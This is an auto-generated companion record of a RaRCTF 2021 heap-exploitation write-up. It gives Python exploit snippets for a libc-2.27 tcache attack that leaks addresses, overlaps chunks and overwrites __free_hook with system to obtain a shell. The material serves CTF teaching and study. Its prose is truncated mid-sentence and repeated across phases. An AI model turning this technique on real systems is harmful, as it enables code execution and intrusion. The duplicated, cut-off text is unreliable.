# unintended

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6C965E2970416A44`
> Repository: nobodyisnobody/write-ups
> Original path: RaRCTF.2021/pwn/unintended/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/unintended/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** RaRCTF.2021
**Difficulty:** 

## Description

Unintended was a heap challenge from RaRCTF. the libc version was libc-2.27, which is the standard version for Ubuntu 18.04, is has tcache activated, and is vulnerable to many attacks. It wasn't a hard challenge, but could be interesting to analyse for people beginning with heap exploitation. first let's have a look at various binary protections: ok , the program present to us a classic heap menu challenge.. while basically, permits to allocate a bloc, view it , delete it, and edit it...

## Concept

"Make a challenge" When we choose "Make a challenge", the program ask for a challenge number first: We see in the code that we can create up to 10 challenges, (0 to 9). The bloc allocated address are stored in a challenges[] table, of 10 entries. It checks if the index is in the 0 to 9 range, and if the challenges[index] entry is zero. then it allocates a blocs of 0x30 bytes in this bloc: at offset 0, it ask for "Challenge category" and store it as char string of max 16 bytes at offset 0x10, it ask for "Challenge name" and store it as char string of max 16 bytes at offset 0x20 it store a pointer to a second bloc, that you are first asked for its length (free) "Challenge Description Length" a

## Objective

Reproduce the documented solution for unintended and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Let"s Prepare for War.
- 2. Let"s Prepare for War. (command 2)
- 2. Let's start the War !!!
- 2. Let's start the War !!! (command 2)

## Tools

python, gdb, strings

## Phases

### analysis: 2. Let"s Prepare for War.

First as the binary has PIE protection on, we need to leak libc base address & heap base address. as we can choose the size of the chunk allocated, depending on the requested size, we can allocate data in unsorted bin, or tcache, or even mmaped chunk before libc, so this is a relatively easy task. there are many ways to do it. Let's first leak libc address. There is no Use After Free (UAF) vulnerability in show chunk function, so we need to allocate a chunk again (same size) at the place we want

```python
add(0,'web', 'A', 0x428, 'aaa', 1000)
add(1,'web', 'B', 0x38, 'aaa', 1000)
add(2,'web', 'C', 0x38, 'aaa', 1000)
free(0)
free(2)
free(1)
add(0,'web', 'A', 0x428, '\xa0', 1000)
deploy(0)
```

### analysis: 2. Let"s Prepare for War. (command 2)

First as the binary has PIE protection on, we need to leak libc base address & heap base address. as we can choose the size of the chunk allocated, depending on the requested size, we can allocate data in unsorted bin, or tcache, or even mmaped chunk before libc, so this is a relatively easy task. there are many ways to do it. Let's first leak libc address. There is no Use After Free (UAF) vulnerability in show chunk function, so we need to allocate a chunk again (same size) at the place we want

```python
add(1,'X', 'B', 0x38, '\x80', 1000)
deploy(1)
```

### analysis: 2. Let's start the War !!!

Ok, at this point, we have all we need , we know the libc base address, and we know the heap base address. This is all we need. We are gonna try to have chunks overlapping, so that by editing a chunk we will edit the metadata and data of a previously freed chunk. As there are no UAF vulnerability in edit function, it will be impossible to do it, without overlapping chunk. Basically, this is the same attack that the one explained in the VERY GOOD github of Shellphish, named "how2heap" https://git

```python
add(2,'web', 'A', 0x4f8, 'a'*0x4f8, 1000)
add(3,'web', 'B', 0x4f8, 'b'*0x4f8, 1000)
add(4,'web', 'C', 0x78, 'c'*0x78, 1000)
free(3)
patch(2,'A'*0x4f8+p16(0x581))
free(4)
payload = 'D'*0x530+p64(0)+p64(0x81)+p64(libc.symbols['__free_hook'])+p64(heap_base+0x10)
add(3,'web', 'D', 0x578, payload, 1000)
```

### analysis: 2. Let's start the War !!! (command 2)

Ok, at this point, we have all we need , we know the libc base address, and we know the heap base address. This is all we need. We are gonna try to have chunks overlapping, so that by editing a chunk we will edit the metadata and data of a previously freed chunk. As there are no UAF vulnerability in edit function, it will be impossible to do it, without overlapping chunk. Basically, this is the same attack that the one explained in the VERY GOOD github of Shellphish, named "how2heap" https://git

```python
payload = 'D'*0x530+p64(0)+p64(0x81)+p64(libc.symbols['__free_hook'])+p64(heap_base+0x10)
add(3,'web', 'D', 0x578, payload, 1000)
```

### analysis: 2. Let's start the War !!! (command 3)

Ok, at this point, we have all we need , we know the libc base address, and we know the heap base address. This is all we need. We are gonna try to have chunks overlapping, so that by editing a chunk we will edit the metadata and data of a previously freed chunk. As there are no UAF vulnerability in edit function, it will be impossible to do it, without overlapping chunk. Basically, this is the same attack that the one explained in the VERY GOOD github of Shellphish, named "how2heap" https://git

```python
add(5,'web', 'E', 0x78, '/bin/sh\x00', 1000)
add(6,'web', 'F', 0x78, p64(libc.symbols['system']), 1000)
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `RaRCTF.2021/pwn/unintended/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RaRCTF.2021/pwn/unintended/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
